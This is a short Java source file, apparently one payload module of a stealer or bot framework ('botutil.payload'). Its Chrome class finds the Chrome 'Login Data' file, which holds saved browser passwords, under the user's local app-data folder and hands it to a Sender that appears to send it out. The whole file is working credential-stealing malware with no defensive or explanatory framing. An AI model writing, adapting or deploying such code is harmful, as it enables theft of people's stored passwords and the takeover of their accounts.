package botutil.payload.impl;

import botutil.payload.Payload;
import botutil.payload.Sender;
import botutil.util.FileUtil;

import java.io.File;
import java.util.Optional;

public final class Chrome implements Payload
{
    @Override
    public void execute() throws Exception
    {
        Optional<File> file = FileUtil.getFile(System.getenv("LOCALAPPDATA") + "\\Google\\Chrome\\User Data\\Default\\Login Data");
        file.ifPresent(Sender::send);
    }
}
